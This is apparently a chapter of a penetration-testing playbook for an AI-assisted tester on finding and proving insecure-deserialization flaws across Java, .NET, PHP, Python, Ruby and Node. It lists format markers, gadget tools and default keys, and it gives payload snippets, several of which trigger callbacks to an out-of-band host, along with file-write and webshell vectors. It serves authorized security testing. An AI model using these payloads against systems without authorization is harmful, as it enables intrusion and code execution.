# 04 — Insecure deserialization

## Recognize the format (cookies, hidden fields, params, bodies, headers)
| marker | format | stack |
|---|---|---|
| `rO0AB` (base64) / `AC ED 00 05` (hex) | Java serialized | Java |
| `H4sIA` | gzip (often wrapping Java/JSON) | any |
| `O:8:"Classname":` / `a:2:{` / base64 `Tzo`/`YTo` | PHP serialize | PHP |
| `__VIEWSTATE` without MAC / `/wEP` | .NET ViewState (LosFormatter) | ASP.NET |
| `AAEAAAD/////` | .NET BinaryFormatter | .NET |
| `"$type":` in JSON | JSON.NET TypeNameHandling | .NET |
| `gASV` / `(dp0` / `ccopy_reg` | Python pickle | Python |
| `!!python/object` / `!ruby/object` in YAML | YAML unsafe load | Python/Ruby |
| `BAh` (base64 `\x04\x08`) | Ruby Marshal | Rails cookies |
| `{"rce":"_$$ND_FUNC$$_` | node-serialize | Node |
| `"@type":` in JSON (fastjson) / `["java.util...` (Jackson default typing) | Java JSON polymorphism | Java |

## Safe proof
- **Java**: `URLDNS` gadget (ysoserial) → DNS lookup to `bin/oob url deser-<label>`; pure-JDK, no command run.
  Then gadget-chain fingerprinting by DNS (which libs exist) — still no exec. Command gadgets only after checkpoint.
- **PHP**: change a property type/length and watch errors (`unserialize(): Error at offset`) = reachable;
  gadget chains via phpggc — pick ones whose effect is benign (e.g. a DNS fetch via a file_get_contents gadget) or stop at
  "object injection confirmed + gadget chain X exists in installed version" with evidence. PHAR: `phar://` in file ops.
- **.NET ViewState**: only exploitable with the machineKey (leaked web.config, default keys list via Blacklist3r/badsecrets
  — offline check of the observed VIEWSTATE against known keys is safe). JSON.NET `$type`: ObjectDataProvider gadget = exec → checkpoint.
- **Python pickle / YAML**: `__reduce__` → exec → only an OOB DNS proof (`socket.gethostbyname("<oob>")`) without checkpoint.
- **Rails**: known `secret_key_base` (leaked, default in public repo) → signed Marshal cookie; check with badsecrets offline.
- **fastjson/Jackson**: `{"@type":"java.net.Inet4Address","val":"<oob>"}` → DNS = autotype reachable (safe).

## Tools
ysoserial / ysoserial.net / phpggc / badsecrets / Blacklist3r — the human installs them; ask if missing.
Never send gadgets that write files, spawn shells, or burn CPU.

## Where serialized data travels
Cookies (session/remember-me/`rememberMe` = Apache Shiro AES+Java), hidden form fields (`__VIEWSTATE`,
`javax.faces.ViewState` = JSF), `Authorization`/custom headers, message queues fed by user input, file imports
(`.ser`, `.pkl`, `.joblib`, `.yaml`, `.phar`, Excel with embedded objects), cache keys, export/backup restore, JMX/RMI
ports (recon naabu: 1099, 9010, 7001 T3 WebLogic, 4848, 8686), Java `/invoker/JMXInvokerServlet` (JBoss), Spring
`HttpInvoker` endpoints, .NET Remoting (`.rem`, `.soap`), WCF `NetDataContractSerializer`, SOAP endpoints.

## Java
- **Detect format**: `rO0AB` / `AC ED 00 05`; gzip+Java (`H4sIA` → decompress → `rO0`). JSF ViewState: client-side
  state without MAC (`com.sun.faces.ClientStateSavingPassword` unset / MyFaces encryption off).
- **Proof without exec**: `URLDNS` (JDK only) → DNS to `bin/oob url`. Then **classpath fingerprinting by DNS**: gadget
  probes that only resolve a hostname if a class exists (GadgetProbe / ysoserial `URLDNS` variants per class) — tells
  you which chain (CommonsCollections, Spring, Groovy…) WOULD work. `bin/rce-gadgets deser java <lib>` = chain ↔ lib version.
- **Apache Shiro `rememberMe`**: cookie `rememberMe=deleteMe` in responses = Shiro. Known default AES keys
  (`kPH+bIxk5D2deZiIxcaaaA==` and ~100 more in public lists) → encrypt URLDNS → DNS callback = RCE-class (CVE-2016-4437).
  Check keys offline first against a captured cookie? (not possible without a real cookie: test with URLDNS only).
- **JSON polymorphism**: fastjson `{"@type":"java.net.Inet4Address","val":"<oob>"}` (DNS = autoType reachable);
  Jackson enableDefaultTyping + gadget classes on classpath; XStream (`<sorted-set>`…) XML; SnakeYAML `!!javax.script.
  ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://<oob>/"]]]]` → HTTP fetch = proof (no class
  served = no exec). SnakeYAML < 2.0 `new Yaml()` unsafe by default (CVE-2022-1471).
- **RMI/JMX/T3/IIOP**: version + reachable deserialization port = report candidate; exploitation = checkpoint.
- **Log4j-style lookups** are not deserialization but often paired: chapter 06.

## .NET
- **ViewState**: `__VIEWSTATEGENERATOR` + `__VIEWSTATE`; MAC disabled (rare, old) or **machineKey known** (leaked
  web.config, default keys in docs/StackOverflow, Sitecore/SharePoint/DNN product defaults). Check the captured
  VIEWSTATE against known keys OFFLINE with badsecrets (`bin/rce-gadgets secrets`) — zero requests. Key match =
  critical (forged ViewState with `TypeConfuseDelegate`/`TextFormattingRunProperties` → exec; checkpoint).
- **Telerik UI**: `Telerik.Web.UI.WebResource.axd?type=rau` → RadAsyncUpload; CVE-2019-18935 (JSON deserialization
  with known/default encryption keys CVE-2017-11317). Detection: the handler responds + version in JS/DLL resources.
- **JSON.NET** `TypeNameHandling != None`: `"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework"`.
  Safe check: a `$type` of a harmless type that produces a distinctive error (type resolution error vs ignored).
- **BinaryFormatter/LosFormatter/SoapFormatter/NetDataContractSerializer/ObjectStateFormatter**: ysoserial.net gadgets
  (`bin/rce-gadgets deser dotnet <formatter>`). .NET 5+ removed/obsoleted BinaryFormatter (9.0 throws) — mostly .NET
  Framework 4.x targets.
- **SOAPwn (watchTowr, Black Hat EU 2025)**: .NET Framework `HttpWebClientProtocol` (base of SOAP client proxies)
  accepts `file://` URLs → `FileWebRequest` → the "SOAP request" is WRITTEN TO A FILE (arbitrary file write, e.g.
  `.aspx`/`.cshtml` webshell in the web root) or `\\host\share` → NTLM relay. Main vector: apps that let users supply a
  **WSDL URL** and generate a client proxy dynamically (`ServiceDescriptionImporter`) — the attacker's WSDL sets the
  service address to `file:///…`. Hunt: "import WSDL", "SOAP connector", "web service URL" features in .NET apps
  (Barracuda Service Center RMM, Ivanti EPM, Umbraco 8 were affected). Safe proof: an OOB HTTP fetch of your WSDL
  (`bin/oob url`) shows the server loads attacker WSDL; file write → checkpoint. Microsoft declined to fix.

## PHP
- `unserialize()` on cookies/params: base64 `Tzo`/`YTo`, raw `O:4:"User":2:{…}`. Safe checks: change an integer to a
  string type / truncate → `unserialize(): Error at offset` notice or behaviour change = reachable.
- Object injection → magic methods (`__wakeup`, `__destruct`, `__toString`) of classes in the app/framework.
  `bin/rce-gadgets deser php <framework>` lists phpggc chains + version ranges (Laravel, Symfony, Monolog, Guzzle,
  Yii, Magento, WordPress plugins, Drupal…). Prefer chains of type `INFO`/`SSRF`/`FR` for a proof; `RCE`/`FW` = checkpoint.
- **PHAR**: file operations on attacker paths (`file_exists`, `getimagesize`, `fopen`) with `phar://` trigger
  deserialization of the PHAR metadata (PHP < 8.0 for all FS functions; 8.0+ only explicit `Phar` usage). Needs an
  uploaded file you control (polyglot JPEG/PHAR) + a path param.
- Laravel: `APP_KEY` leak → encrypted cookie/`_token` → `unserialize` (CVE-2018-15133 class) — APP_KEY found in
  `.env` exposure is the lead; badsecrets checks Laravel keys offline.

## Python
- pickle (`gASV`, `\x80\x04\x95`), `jsonpickle` (`py/object`), PyYAML `yaml.load` without SafeLoader
  (`!!python/object/apply:`), `shelve`, ML models (`.pkl`, `.joblib`, PyTorch `.pt` before `weights_only=True` default
  in torch 2.6). Proof: `__reduce__` → `socket.gethostbyname("<oob>")` (DNS only). Django `PickleSerializer` +
  leaked `SECRET_KEY` → signed pickle session.
## Ruby
- Marshal (`BAh` base64 / `\x04\x08`), Rails cookies with `secret_key_base` leak (badsecrets checks Rails keys),
  `YAML.load` (Psych < 4 unsafe default), Oj/`JSON.load` with `create_additions`. Universal gadget chains exist per Ruby
  version (`bin/rce-gadgets search "ruby.*gadget"`). Proof: chain variant that performs a DNS/HTTP fetch.
## Node
- `node-serialize` (`_$$ND_FUNC$$_` IIFE), `serialize-javascript` eval patterns, `funcster`, `cryo`; YAML `js-yaml`
  < 4 with `!!js/function`. Proof: `require('dns').lookup('<oob>')`.
